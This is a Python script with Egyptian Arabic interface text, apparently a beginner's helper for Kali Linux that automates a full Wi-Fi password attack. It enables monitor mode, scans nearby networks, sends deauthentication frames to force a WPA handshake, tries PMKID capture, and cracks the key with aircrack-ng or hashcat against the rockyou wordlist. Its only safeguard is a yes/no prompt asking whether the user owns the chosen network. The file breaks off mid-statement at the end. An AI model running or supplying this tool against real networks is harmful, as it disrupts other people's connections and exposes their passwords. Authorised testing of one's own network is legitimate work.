#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
wifi_ar.py — مساعد عربي لاختبار شبكة الواي فاي بتاعتك إنت.

بيشتغل على كالي لينكس، وبيستخدم الأدوات الموجودة فيها:
airmon-ng, airodump-ng, aireplay-ng, aircrack-ng
وبيستخدم hcxdumptool / hashcat لو كانوا متسطّبين.

القاعدة الوحيدة: الشبكة اللي إنت تختارها برقمها، وبتاعتك إنت
أو معاك تصريح مكتوب من صاحبها.

التشغيل:  sudo python3 wifi_ar.py
فحص سريع من غير أي هجوم:  sudo python3 wifi_ar.py --check
"""

import argparse
import atexit
import glob
import gzip
import os
import re
import shutil
import signal
import subprocess
import sys
import tempfile
import threading
import time
from datetime import datetime

VERSION = "1.0"

MAC_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")

USE_COLOR = sys.stdout.isatty()


def _c(code, text):
    return f"\033[{code}m{text}\033[0m" if USE_COLOR else text


def ok(t):
    return _c("92", t)


def err(t):
    return _c("91", t)


def warn(t):
    return _c("93", t)


def info(t):
    return _c("96", t)


def bold(t):
    return _c("1", t)


def dim(t):
    return _c("2", t)


LOG_PATH = None


def _log(line):
    if not LOG_PATH:
        return
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except OSError:
        pass


def out(msg=""):
    print(msg)
    _log(re.sub(r"\033\[[0-9;]*m", "", msg))


def header(title):
    out("")
    out(bold("── " + title + " " + "─" * max(2, 46 - len(title))))


def ask(prompt):
    try:
        return input(prompt)
    except EOFError:
        print()
        raise KeyboardInterrupt


YES = {"y", "yes", "نعم", "ايوه", "أيوه", "ايوة", "تمام", "ok", "اه", "آه"}
NO = {"n", "no", "لأ", "لا", "لاء"}


def ask_yes(prompt, default=False):
    hint = "[Y/n]" if default else "[y/N]"
    while True:
        s = ask(f"{prompt} {hint} ").strip().lower()
        if not s:
            return default
        if s in YES:
            return True
        if s in NO:
            return False
        out("اكتب y أو n.")


# ───────────────────────── تشغيل الأوامر ─────────────────────────

def run(cmd, timeout=None):
    """بيرجع (كود الخروج، الناتج كله). مبياخدش أي إدخال من المستخدم."""
    try:
        p = subprocess.run(
            cmd,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            errors="replace",
            timeout=timeout,
        )
        return p.returncode, p.stdout or ""
    except FileNotFoundError:
        return 127, ""
    except subprocess.TimeoutExpired as e:
        txt = e.output or ""
        if isinstance(txt, bytes):
            txt = txt.decode("utf-8", "replace")
        return 124, txt
    except OSError as e:
        return 126, str(e)


def which(name):
    return shutil.which(name)


# ───────────────────────── الحالة ─────────────────────────

class State:
    iface = None          # الإنترفيس الأصلي
    mon = None            # إنترفيس المراقبة
    killed_nm = False     # وقفنا NetworkManager؟
    airodump = None       # عملية الالتقاط الشغالة
    cleaned = False


ST = State()
WORKDIR = os.path.expanduser("~/wifi-lab")


# ───────────────────────── 0) التنبيه ─────────────────────────

def step_legal():
    out(bold("=" * 56))
    out(bold("   مساعد الواي فاي — لشبكتك إنت بس"))
    out(bold("=" * 56))
    out("")
    out("الأداة دي بتشتغل على شبكة واحدة بس: اللي إنت تختارها برقمها من القايمة.")
    out(warn("استخدامها على شبكة مش بتاعتك، أو من غير تصريح مكتوب من صاحبها، جريمة."))
    out("الشبكة اللي مش بتاعتك مفيش، ولو اختارتها الأداة هتسألك تأكد الأول.")
    out("")
    out(dim("التقرير الكامل بيتكتب في ملف نصي، عشان لو الحروف العربية طلعت مقلوبة في الترمينال."))
    out("")


# ───────────────────────── 1) صلاحيات ─────────────────────────

def step_root():
    if os.geteuid() == 0:
        return
    if os.environ.get("WIFI_AR_TEST_NO_ROOT") == "1":
        out(dim("(وضع تجربة: تخطّي فحص root)"))
        return
    out(err("الأداة محتاجة تشتغل بصلاحيات root."))
    out("شغّلها كده:  sudo python3 wifi_ar.py")
    out("ولو مش عارف إنت في أنهي مجلد:  sudo python3 \"$(pwd)/wifi_ar.py\"")
    sys.exit(1)


# ───────────────────────── 2) الأدوات ─────────────────────────

REQUIRED = ["airmon-ng", "airodump-ng", "aireplay-ng", "aircrack-ng"]


def step_tools():
    header("الأدوات")
    missing = [t for t in REQUIRED if not which(t)]
    if missing:
        out(err("ناقص أدوات: " + " ".join(missing)))
        out("نزّلها بالأمر ده وبعدها شغّل الأداة تاني:")
        out("  sudo apt update && sudo apt install -y aircrack-ng")
        sys.exit(1)
    out(ok("الأدوات الأساسية موجودة: ") + "aircrack-ng suite")
    extra = []
    for t in ("iw", "hcxdumptool", "hcxpcapngtool", "hashcat", "lsusb"):
        if which(t):
            extra.append(t)
    if extra:
        out(dim("موجود كمان: " + ", ".join(extra)))


# ───────────────────────── 3) الأدابتور ─────────────────────────

def wireless_ifaces():
    """[(اسم الإنترفيس، النوع)] — النوع زي managed أو monitor."""
    found = []
    rc, o = run(["iw", "dev"], timeout=15)
    if rc == 0:
        cur = None
        for line in o.splitlines():
            s = line.strip()
            m = re.match(r"^Interface\s+(\S+)$", s)
            if m:
                cur = m.group(1)
                continue
            if cur and s.startswith("type "):
                found.append((cur, s.split(None, 1)[1].strip()))
                cur = None
    if not found:
        for p in sorted(glob.glob("/sys/class/net/*")):
            n = os.path.basename(p)
            if n == "lo" or n.startswith("docker"):
                continue
            if os.path.isdir(os.path.join(p, "wireless")):
                found.append((n, "managed"))
    return found


def usb_has_ar9271():
    if not which("lsusb"):
        return None
    rc, o = run(["lsusb"], timeout=15)
    if rc != 0:
        return None
    low = o.lower()
    return "0cf3:9271" in low or "ar9271" in low or "ath9k" in low


def step_adapter(preferred=None):
    header("1) الأدابتور")
    ifs = wireless_ifaces()
    if preferred:
        names = [n for n, _ in ifs]
        if preferred in names:
            ST.iface = preferred
            out(ok(f"بستخدم الإنترفيس: {preferred}"))
            return preferred
        out(err(f"مفيش إنترفيس اسمه {preferred}."))
        out("الإنترفيسات الموجودة: " + (", ".join(names) if names else "مفيش ولا واحد"))
        sys.exit(1)

    managed = [(n, t) for n, t in ifs if t != "monitor"]
    if not managed:
        mon_only = [n for n, t in ifs if t == "monitor"]
        if mon_only:
            ST.mon = mon_only[0]
            out(warn(f"الإنترفيس {ST.mon} لسه في وضع المراقبة من تشغيل سابق."))
            out("هكمل بيه على طول، وفي الآخر هرجّعه لوضعه العادي.")
            return None
        found_usb = usb_has_ar9271()
        if found_usb:
            out(warn("الأدابتور متوصل بالجهاز، بس كالي مش شايفاه كإنترفيس شبكة."))
            out("ده بيحصل في حالتين:")
            out("  1) الدرايفر مش محمّل. جرّب:  sudo modprobe ath9k_htc")
            out("  2) كالي شغالة في في إم، والأدابتور مش معمول له USB pass-through.")
            out("     في VMware:  VM > Removable Devices > TP-Link TL-WN722N > Connect")
            out("     في VirtualBox:  Devices > USB > TP-Link TL-WN722N")
            out("     وبعدها اقفل الفي إم وافتحها تاني.")
        elif found_usb is False:
            out(err("مفيش أدابتور واي فاي متوصل بالجهاز خالص."))
            out("وصّل الـTL-WN722N V1، واتأكد إن لمبته بيضيء، وبعدها شغّل الأداة تاني.")
            out(dim("لو هو متوصل فعلاً:  lsusb  وشوف فيه سطر فيه Atheros ولا لأ."))
        else:
            out(err("مفيش إنترفيس واي فاي ظاهر."))
            out("اتأكد إن الأدابتور متوصل، وشغّل:  ip link")
        sys.exit(1)

    if len(managed) == 1:
        ST.iface = managed[0][0]
        out(ok(f"لقيت الأدابتور: {ST.iface}"))
        return ST.iface

    out("فيه أكتر من إنترفيس واي فاي. اختار اللي عليه الأدابتور:")
    for i, (n, t) in enumerate(managed, 1):
        out(f"  [{i}] {n}   ({t})")
    while True:
        s = ask(f"الرقم (1-{len(managed)}): ").strip()
        if s.isdigit() and 1 <= int(s) <= len(managed):
            ST.iface = managed[int(s) - 1][0]
            out(ok(f"بستخدم: {ST.iface}"))
            return ST.iface
        out(err("رقم غلط."))


# ───────────────────────── 4) وضع المراقبة ─────────────────────────

def step_monitor():
    header("2) وضع المراقبة")
    out("في الخطوة دي الأدابتور بيتحول من وضع عادي لوضع مراقبة، عشان يشوف الشبكات.")
    if ask_yes("أوقف NetworkManager شوية؟ (بيقطع النت عنك لحد ما نخلص)", default=True):
        rc, o = run(["airmon-ng", "check", "kill"], timeout=60)
        if rc == 0:
            ST.killed_nm = True
            out(ok("وقفت الخدمات اللي بتعطّل المراقبة."))

    before = {n for n, _ in wireless_ifaces()}
    rc, o = run(["airmon-ng", "start", ST.iface], timeout=60)
    mon = None
    m = re.search(r"monitor mode (?:vif )?enabled .*?on\s+\[?phy\d+\]?(\S+)", o)
    if m:
        mon = m.group(1).strip("()")
    if not mon:
        m = re.search(r"(\w*mon\w*)", o)
        if m:
            mon = m.group(1)
    if not mon:
        after = wireless_ifaces()
        new = [n for n, t in after if n not in before and t == "monitor"]
        if new:
            mon = new[0]

    if not mon or not any(n == mon for n, _ in wireless_ifaces()):
        out("")
        out(err("وضع المراقبة ما اشتغلش."))
        low = o.lower()
        if "rfkill" in low:
            out("الواي فاي مقفول من النظام (rfkill). افتحه وبعدين جرّب تاني:")
            out("  sudo rfkill unblock all")
        elif "busy" in low or "operation not possible" in low:
            out("الإنترفيس مشغول بخدمة تانية. جرّب:")
            out("  sudo airmon-ng check kill")
            out(f"  sudo ip link set {ST.iface} down")
        else:
            out("ده مش عيب فيك. أشهر سببين:")
            out("  • الشريحة مش بتدعم monitor mode (الـV2 والـV3 من نفس الموديل مش بتدعمها).")
            out("  • الأدابتور مش موصول للفي إم صح، أو الدرايفر مش محمّل.")
        out(dim(o.strip()[:600]))
        out("")
        out("جرّب:  sudo airmon-ng   وشوف العمود Interface فيه إيه.")
        sys.exit(1)

    ST.mon = mon
    out(ok(f"وضع المراقبة شغال على: {mon}"))
    if "ath9k_htc" in o.lower() or "ar9271" in o.lower():
        out(dim("الشريحة: Atheros AR9271 (ath9k_htc) — بتدعم monitor mode و injection."))
    return mon


# ───────────────────────── 5) المسح ─────────────────────────

class AP:
    def __init__(self, bssid, channel, privacy, cipher, auth, power, essid):
        self.bssid = bssid
        self.channel = channel
        self.privacy = privacy
        self.cipher = cipher
        self.auth = auth
        self.power = power
        self.essid = essid

    @property
    def enc(self):
        p = (self.privacy or "").upper()
        a = (self.auth or "").upper()
        if "WPA3" in p or "SAE" in a:
            return "WPA3"
        if "WPA2" in p:
            return "WPA2"
        if "WPA" in p:
            return "WPA"
        if "WEP" in p:
            return "WEP"
        if "OPN" in p or not p:
            return "مفتوحة"
        return p or "؟"

    @property
    def name(self):
        return self.essid if self.essid else "(اسم مخفي)"


def parse_csv(path):
    """بيقرا ملف airodump-ng بصيغة CSV ويرجّع (شبكات، عملاء)."""
    aps, clients = [], {}
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            raw = f.read()
    except OSError:
        return aps, clients

    section = "ap"
    for line in raw.splitlines():
        s = line.strip()
        if not s:
            section = "sta"
            continue
        if s.startswith("BSSID") or s.startswith("Station MAC"):
            section = "sta" if s.startswith("Station MAC") else "ap"
            continue
        parts = [p.strip() for p in s.split(",")]
        if section == "ap":
            if len(parts) < 14 or not MAC_RE.match(parts[0]):
                continue
            essid = ",".join(parts[13:-1]).strip() if len(parts) > 15 else parts[13].strip()
            if essid.startswith("<length:"):
                essid = ""
            try:
                power = int(parts[8])
            except ValueError:
                power = -100
            aps.append(AP(parts[0].upper(), parts[3], parts[5], parts[6], parts[7], power, essid))
        else:
            if len(parts) < 6 or not MAC_RE.match(parts[0]):
                continue
            bssid = parts[5].upper()
            if MAC_RE.match(bssid):
                clients.setdefault(bssid, []).append(parts[0].upper())
    return aps, clients


def signal_label(p):
    if p >= -50:
        return "قوي جداً"
    if p >= -62:
        return "قوي"
    if p >= -72:
        return "متوسط"
    if p >= -85:
        return "ضعيف"
    return "بعيد"


def bars(p):
    if p >= -55:
        return "▂▄▆█"
    if p >= -67:
        return "▂▄▆_"
    if p >= -78:
        return "▂▄__"
    return "▂___"


def step_scan(seconds=25):
    header("3) مسح الشبكات")
    os.makedirs(WORKDIR, exist_ok=True)
    tmp = tempfile.mkdtemp(prefix="wifiar-scan-")
    prefix = os.path.join(tmp, "scan")
    out(f"بمسح {seconds} ثانية. سيب الجهاز في مكانه ومتلمسوش.")
    out(dim("كل ما تقرب من الراوتر، الإشارة تبقى أقوى والالتقاط يبقى أسهل."))
    out("")

    proc = subprocess.Popen(
        ["airodump-ng", "--output-format", "csv", "--write-interval", "1", "-w", prefix, ST.mon],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        for i in range(seconds):
            time.sleep(1)
            filled = int(28 * (i + 1) / seconds)
            sys.stdout.write("\r  " + "█" * filled + "·" * (28 - filled) + f"  {i + 1}/{seconds}ث")
            sys.stdout.flush()
        print()
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=8)
        except subprocess.TimeoutExpired:
            proc.kill()

    csvs = sorted(glob.glob(prefix + "-*.csv"))
    aps, clients = ([], {})
    if csvs:
        aps, clients = parse_csv(csvs[-1])
    try:
        shutil.rmtree(tmp, ignore_errors=True)
    except OSError:
        pass
    return aps, clients


def show_aps(aps):
    header("4) الشبكات اللي لقيتها")
    if not aps:
        out(err("مفيش شبكات ظهرت خالص."))
        out("الأسباب المعتادة:")
        out("  • الأدابتور مش في وضع المراقبة فعلاً.")
        out("  • مفيش شبكات 2.4 جيجا حواليك (الـAR9271 مش بيشوف 5 جيجا).")
        out("  • محتاج تقرب من الراوتر.")
        return

    ordered = sorted(aps, key=lambda a: a.power, reverse=True)
    for i, ap in enumerate(ordered, 1):
        out(bold(f"[{i}] {ap.name}"))
        out(f"     الماك: {ap.bssid}   القناة: {ap.channel}   التشفير: {ap.enc}   "
            f"الإشارة: {ap.power} dBm {bars(ap.power)} ({signal_label(ap.power)})")
        if i == 1:
            out(dim("     ↑ دي أقوى إشارة، يعني غالباً الأقرب ليك"))
        if ap.enc == "WPA3":
            out(warn("     WPA3: التكسير بالورلدليست مش هينفع عليها (SAE)، بس التمرين عليها مفيد."))
        elif ap.enc == "WEP":
            out(warn("     WEP: تشفير قديم وضعيف جداً، بيتكسر في دقايق."))
        elif ap.enc == "مفتوحة":
            out(dim("     مفتوحة: مفيش باسورد أصلاً."))
        out("")
    out(dim("مفيش شبكة هنا مفترض إنها بتاعتك. إنت اللي بتختار."))
    return ordered


def step_choose(ordered):
    header("5) اختيار الشبكة")
    while True:
        s = ask(f"اكتب رقم الشبكة اللي عايز تشتغل عليها (1-{len(ordered)}): ").strip()
        if not s:
            continue
        if not s.isdigit() or not (1 <= int(s) <= len(ordered)):
            out(err("رقم غلط. اكتب رقم من القايمة."))
            continue
        ap = ordered[int(s) - 1]
        out("")
        out(f"اخترت: {bold(ap.name)}")
        out(f"        {ap.bssid}   قناة {ap.channel}   {ap.enc}")
        out("")
        if not ask_yes("الشبكة دي بتاعتك إنت، أو معاك تصريح مكتوب من صاحبها؟", default=False):
            out(warn("وقفت. مفيش شبكة اتختارت."))
            sys.exit(2)
        return ap


# ───────────────────────── 6) الالتقاط ─────────────────────────

def handshake_count(capfile):
    if not os.path.isfile(capfile):
        return 0
    rc, o = run(["aircrack-ng", capfile], timeout=90)
    m = re.search(r"\((\d+)\s+handshake", o)
    if m:
        return int(m.group(1))
    return 1 if "WPA handshake" in o else 0


def deauth(ap, clients, count=10):
    target = clients[0] if clients else None
    cmd = ["aireplay-ng", "--deauth", str(count), "-a", ap.bssid]
    if target:
        cmd += ["-c", target]
    cmd.append(ST.mon)
    out(dim("  " + " ".join(cmd)))
    rc, o = run(cmd, timeout=45)
    return rc, o


def start_airodump(ap, prefix):
    cmd = [
        "airodump-ng",
        "--bssid", ap.bssid,
        "--channel", str(ap.channel),
        "--write", prefix,
        "--output-format", "pcap,csv",
        "--write-interval", "1",
        ST.mon,
    ]
    proc = subprocess.Popen(
        cmd, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT, text=True, errors="replace",
    )
    ST.airodump = proc
    lines = []

    def pump():
        try:
            for line in proc.stdout:
                lines.append(line.rstrip())
        except (ValueError, OSError):
            pass

    threading.Thread(target=pump, daemon=True).start()
    return proc, lines


def wait_for_handshake(capfile, proc, lines, deadline):
    while time.time() < deadline:
        if any("WPA handshake" in ln for ln in lines[-40:]):
            if handshake_count(capfile):
                return True
        if handshake_count(capfile):
            return True
        if proc.poll() is not None:
            break
        time.sleep(4)
    return bool(handshake_count(capfile))


def step_capture(ap, clients, allow_deauth=True):
    header("6) التقاط الـhandshake")
    out("الـhandshake هو المصافحة اللي بتحصل لما جهاز يتصل بالشبكة.")
    out("من غيرها مفيش تكسير. بنمسكها إما بجهاز بيدخل لوحده، أو بنفصل جهاز لحظة.")
    os.makedirs(WORKDIR, exist_ok=True)
    stamp = datetime.now().strftime("%H%M%S")
    prefix = os.path.join(WORKDIR, f"cap-{ap.bssid.replace(':', '')}-{stamp}")
    out(dim(f"ملفات الالتقاط: {prefix}-01.cap"))

    proc, lines = start_airodump(ap, prefix)
    capfile = prefix + "-01.cap"
    found = False
    try:
        out("")
        out("بسمع الشبكة... لو فيه جهاز بيدخل عليها دلوقتي، الـhandshake هيقع لوحده.")
        deadline = time.time() + 25
        found = wait_for_handshake(capfile, proc, lines, deadline)

        bursts = 0
        while not found and allow_deauth and bursts < 3:
            bursts += 1
            out("")
            out(info(f"محاولة {bursts}/3: ببعت ديهوث عشان جهاز يعيد الاتصال."))
            deauth(ap, clients)
            deadline = time.time() + 25
            found = wait_for_handshake(capfile, proc, lines, deadline)
            if found:
                break
            out(dim("  لسه. ممكن مفيش جهاز متوصل، أو الشبكة بتستخدم WPA3."))

        if not found and proc.poll() is not None:
            out("")
            out(warn("الالتقاط نفسه وقف قبل ما نلاقي حاجة."))
            out("غالباً الأدابتور اتفصل، أو إنترفيس المراقبة اتقفل. شغّل الأداة تاني.")

        if not found:
            out("")
            out(err("ممسكناش handshake."))
            out("ده مش فشل نهائي، ده معناه إن مفيش جهاز اتصل بالشبكة في الوقت ده. جرّب:")
            out("  • وصّل موبايلك إنت بالشبكة، وافصل، ووصّل تاني والأداة شغالة.")
            out("  • اقرب من الراوتر.")
            out("  • لو الشبكة WPA3، الـhandshake بتاعها مش بيتكسر بالورلدليست أصلاً.")
            out(dim(f"  الملف موجود لو حبيت تحاول تاني: {capfile}"))
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=8)
            except subprocess.TimeoutExpired:
                proc.kill()
        ST.airodump = None

    return (capfile if found else None)


# ───────────────────────── 7) PMKID (اختياري) ─────────────────────────

def try_pmkid(ap, seconds=90):
    """محاولة PMKID على الشبكة المختارة بس، لو hcxdumptool موجود."""
    if not which("hcxdumptool") or not which("hcxpcapngtool"):
        return None
    out("")
    out(info("بجرب طريقة تانية: PMKID (من غير ما نفصل أي جهاز)."))
    out(dim("مش كل راوتر بيبعتها. لو مجابتش حاجة، مش مشكلة."))

    flt = os.path.join(WORKDIR, "pmkid-filter.txt")
    with open(flt, "w", encoding="utf-8") as f:
        f.write(ap.bssid + "\n")
    outp = os.path.join(WORKDIR, f"pmkid-{ap.bssid.replace(':', '')}.pcapng")

    rc, ver = run(["hcxdumptool", "--version"], timeout=20)
    m = re.search(r"\b(\d+)\.\d+", ver)
    if m:
        flags = ["-w"] if int(m.group(1)) >= 7 else ["-o"]
    else:
        flags = ["-w", "-o"]

    def grab(flag):
        if os.path.isfile(outp):
            os.remove(outp)
        cmd = ["hcxdumptool", "-i", ST.mon, flag, outp,
               "--filterlist_ap=" + flt, "--filtermode=2", "--enable_status=1"]
        proc = subprocess.Popen(cmd, stdin=subprocess.DEVNULL,
                                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            for i in range(seconds):
                time.sleep(1)
                if i % 15 == 14:
                    out(dim(f"  {i + 1}ث..."))
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                proc.kill()
        return os.path.isfile(outp) and os.path.getsize(outp) > 0

    got = False
    for flag in flags:
        if grab(flag):
            got = True
            break
    if not got:
        out(warn("PMKID مجابش حاجة. الراوتر ده مش بيبعتها، أو محتاج وقت أطول."))
        return None

    hashfile = os.path.join(WORKDIR, f"pmkid-{ap.bssid.replace(':', '')}.22000")
    rc, o = run(["hcxpcapngtool", "-o", hashfile, outp], timeout=120)
    if not os.path.isfile(hashfile) or os.path.getsize(hashfile) == 0:
        out(warn("الملف اتلقط بس مفيهوش PMKID صالح."))
        return None
    out(ok("لقيت PMKID."))
    return hashfile


# ───────────────────────── 8) التكسير ─────────────────────────

def _gunzip(path):
    plain = path[:-3] if path.endswith(".gz") else path + ".out"
    out("بفك ضغط " + os.path.basename(path) + " ... (دقيقة كده)")
    try:
        with gzip.open(path, "rb") as src, open(plain, "wb") as dst:
            shutil.copyfileobj(src, dst)
        out(ok("اتفك. الملف: " + plain))
        return plain
    except OSError as e:
        out(err("مش قادر أفك الضغط: ") + str(e))
        return None


def find_wordlist(explicit=None):
    if explicit:
        if not os.path.isfile(explicit):
            out(err(f"الملف مش موجود: {explicit}"))
            return None
        if explicit.endswith(".gz"):
            return _gunzip(explicit)
        return explicit
    plain = "/usr/share/wordlists/rockyou.txt"
    if os.path.isfile(plain):
        return plain
    if os.path.isfile(plain + ".gz"):
        return _gunzip(plain + ".gz")
    return None


def crack_aircrack(capfile, ap, wordlist):
    log = os.path.join(WORKDIR, f"crack-{ap.bssid.replace(':', '')}.log")
    cmd = ["aircrack-ng", "-w", wordlist, "-b", ap.bssid, capfile]
    out(dim("  " + " ".join(cmd)))
    with open(log, "w", encoding="utf-8", errors="replace") as f:
        proc = subprocess.Popen(cmd, stdin=subprocess.DEVNULL, stdout=f,
                                stderr=subprocess.STDOUT)
        start = time.time()
        pw = None
        while proc.poll() is None:
            time.sleep(3)
            try:
                with open(log, "r", encoding="utf-8", errors="replace") as r:
                    txt = r.read()
            except OSError:
                continue
            m = re.search(r"KEY FOUND!\s*\[\s*(.*?)\s*\]", txt)
            if m:
                pw = m.group(1)
                break
            mins = int((time.time() - start) // 60)
            sys.stdout.write(f"\r  شغال... {mins} دقيقة")
            sys.stdout.flush()
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                proc.kill()
    print()
    try:
        with open(log, "r", encoding="utf-8", errors="replace") as r:
            txt = r.read()
    except OSError:
        txt = ""
    m = re.search(r"KEY FOUND!\s*\[\s*(.*?)\s*\]", txt)
    if m:
        return m.group(1)
    return pw


def crack_hashcat(hashfile, wordlist):
    if not which("hashcat"):
        return None
    pot = os.path.join(WORKDIR, "hashcat.potfile")
    cmd = ["hashcat", "-m", "22000", "-a", "0", hashfile, wordlist,
           "--potfile-path", pot, "--quiet", "--status", "--status-timer", "15"]
    out(dim("  " + " ".join(cmd)))
    rc, o = run(cmd, timeout=None)
    rc2, shown = run(["hashcat", "-m", "22000", hashfile, "--show", "--potfile-path", pot],
                     timeout=120)
    if rc2 == 0 and shown.strip():
        parts = shown.strip().splitlines()[0].split(":")
        if len(parts) >= 2:
            return parts[-1]
    return None


def step_crack(capfile, ap, wordlist, hashfile=None):
    header("7) التكسير")
    out("هنا بنجرب كل كلمة في الورلدليست على الـhandshake.")
    out("على المعالج ده ممكن ياخد من دقايق لنص ساعة، حسب سرعة الجهاز.")
    out(warn("لو الباسورد مش في الورلدليست، مش هيتلاقي. ده مش عيب فيك ولا في الأداة."))
    out(dim("زهقت؟ Ctrl-C، والجهاز هيرجع لوضعه الطبيعي لوحده."))
    out("")

    pw = None
    if capfile:
        pw = crack_aircrack(capfile, ap, wordlist)
    elif hashfile:
        pw = crack_hashcat(hashfile, wordlist)
        if pw is None:
            out(warn("hashcat مطلعش نتيجة. (على في إم من غير GPU ده متوقع.)"))
            out("بعد كده تقدر تجرب يدوي:  hashcat -m 22000 " + hashfile + " " + wordlist)
    return pw


# ───────────────────────── 9) الرجوع والتنظيف ─────────────────────────

def cleanup():
    """بترجع الجهاز لوضعه الطبيعي. آمنة لو اتنادت أكتر من مرة."""
    if ST.cleaned:
        return
    ST.cleaned = True
    if ST.airodump is not None and ST.airodump.poll() is None:
        ST.airodump.terminate()
        try:
            ST.airodump.wait(timeout=8)
        except subprocess.TimeoutExpired:
            ST.airodump.kill()
    if ST.mon:
        run(["airmon-ng", "stop", ST.mon], timeout=90)
    if ST.killed_nm:
        for svc in ("NetworkManager", "wpa_supplicant"):
            run(["systemctl", "start", svc], timeout=45)
        out(ok("رجّعت NetworkManager. النت هيرجع لوحده بعد ثواني."))


def report(ap, pw, capfile, hashfile):
    header("النتيجة")
    if ap is not None:
        out(f"الشبكة: {bold(ap.name)}  ({ap.bssid})")
    if pw:
        out("")
        out(ok(bold(f"الباسورد:  {pw}")))
        out("")
        out("ده الباسورد اللي كان في الورلدليست. لو دي شبكتك، غيّره لباسورد أطول.")
    else:
        out("")
        out(err("مفيش باسورد اتلاقى."))
        out("يعني واحد من التلاتة:")
        out("  • الباسورد مش في rockyou (وده الأغلب لو باسوردك قوي).")
        out("  • مفيش handshake كامل في الملف.")
        out("  • الشبكة WPA3، ودي مش بتتكسر بالطريقة دي.")
        out("")
        out(dim("جرب ورلدليست أكبر من /usr/share/wordlists، أو كمّل بماسك مخصص."))
    if capfile:
        out("")
        out(dim("ملف الالتقاط: " + capfile))
    if hashfile:
        out(dim("ملف الهاش:   " + hashfile))
    if LOG_PATH:
        out(dim("التقرير الكامل: " + LOG_PATH))
        out(dim("لو الحروف العربية طلعت مقلوبة في الترمينال، افتح الملف ده في محرر نصوص."))


# ───────────────────────── 10) الفحص السريع ─────────────────────────

def do_check():
    header("فحص سريع (من غير أي هجوم)")
    okc = True

    rc, o = run(["airmon-ng"], timeout=30)
    out("الأدوات:")
    for t in REQUIRED + ["iw", "hcxdumptool", "hcxpcapngtool", "hashcat"]:
        p = which(t)
        out(f"  {t:<16} {ok('موجود') if p else err('ناقص')}")
        if t in REQUIRED and not p:
            okc = False

    out("")
    out("الأدابتور:")
    ifs = wireless_ifaces()
    if ifs:
        for n, t in ifs:
            out(f"  {n}   ({t})")
    else:
        okc = False
        out(err("  مفيش إنترفيس واي فاي ظاهر."))
        if usb_has_ar9271():
            out("  الأدابتور متوصل بالـUSB بس مفيش إنترفيس: درايفر مش محمّل أو pass-through ناقص.")
            out("  جرّب:  sudo modprobe ath9k_htc")

    if rc == 0 and o.strip():
        out("")
        out("اللي airmon-ng شايفه:")
        for line in o.strip().splitlines()[:8]:
            out("  " + line)

    out("")
    out("الورلدليست:")
    wl = "/usr/share/wordlists/rockyou.txt"
    if os.path.isfile(wl):
        out(f"  {wl}  {ok('موجود')}")
    elif os.path.isfile(wl + ".gz"):
        out(f"  {wl}.gz  {warn('مضغوط، الأداة هتفكه لوحدها')}")
    else:
        out(err("  rockyou مش موجود."))
        out("  نزّله:  sudo apt install -y wordlists && sudo gunzip /usr/share/wordlists/rockyou.txt.gz")

    out("")
    rc, o = run(["systemd-detect-virt"], timeout=15)
    if rc == 0 and o.strip() and o.strip() != "none":
        out(warn(f"إنت شغال جوه في إم ({o.strip()}). الأدابتور لازم يكون معمول له USB pass-through."))

    out("")
    out(ok("الفحص خلص.") if okc else err("فيه حاجات ناقصة، شوف فوق."))
    return 0 if okc else 1


# ───────────────────────── main ─────────────────────────

def parse_args():
    p = argparse.ArgumentParser(
        prog="wifi_ar.py",
        description="مساعد عربي لاختبار شبكة الواي فاي بتاعتك إنت.",
        epilog="مثال:  sudo python3 wifi_ar.py",
    )
    p.add_argument("--check", action="store_true", help="فحص الأدوات والأدابتور من غير أي هجوم")
    p.add_argument("--interface", metavar="NAME", help="تحديد إنترفيس الواي فاي يدوياً (مثال: wlan0)")
    p.add_argument("--scan-time", type=int, default=25, metavar="N", help="مدة المسح بالثواني (افتراضي 25)")
    p.add_argument("--wordlist", metavar="PATH", help="ورلدليست مخصص بدل rockyou")
    p.add_argument("--no-deauth", action="store_true", help="من غير ما تبعت ديهوث")
    p.add_argument("--no-color", action="store_true", help="من غير ألوان")
    p.add_argument("--version", action="version", version=f"wifi_ar {VERSION}")
    return p.parse_args()


def main():
    global LOG_PATH, USE_COLOR
    args = parse_args()
    if args.no_color:
        USE_COLOR = False

    os.makedirs(WORKDIR, exist_ok=True)
    LOG_PATH = os.path.join(WORKDIR, "wifi-ar-" + datetime.now().strftime("%Y%m%d-%H%M%S") + ".log")

    step_legal()
    step_root()
    if args.check:
        return do_check()
    step_tools()

    ap = pw = capfile = hashfile = None
    try:
        step_adapter(args.interface)
        if ST.mon:
            header("2) وضع المراقبة")
            out(ok(f"بستخدم {ST.mon} زي ما هو."))
        else:
            step_monitor()
        aps, clients = step_scan(max(10, args.scan_time))
        ordered = show_aps(aps)
        if not ordered:
            sys.exit(1)
        ap = step_choose(ordered)

        capfile = step_capture(ap, clients.get(ap.bssid, []), allow_deauth=not args.no_deauth)
        if not capfile:
            hashfile = try_pmkid(ap)
            if not hashfile:
                out("")
                out(err("مفيش حاجة اتلقطت. مش هنكمل."))
                report(ap, None, None, None)
                return 3

        wordlist = find_wordlist(args.wordlist)
        if not wordlist:
            out("")
            out(err("مفيش ورلدليست. من غيرها مفيش تكسير."))
            out("نزّلها:  sudo apt install -y wordlists && sudo gunzip /usr/share/wordlists/rockyou.txt.gz")
            report(ap, None, capfile, hashfile)
            return 4

        pw = step_crack(capfile, ap, wordlist, hashfile)
        report(ap, pw, capfile, hashfile)
        return 0 if pw else 5
    except KeyboardInterrupt:
        out("")
        out(warn("وقفت. برجّع الجهاز لوضعه الطبيعي..."))
        return 130
    finally:
        cleanup()
        if ST.mon:
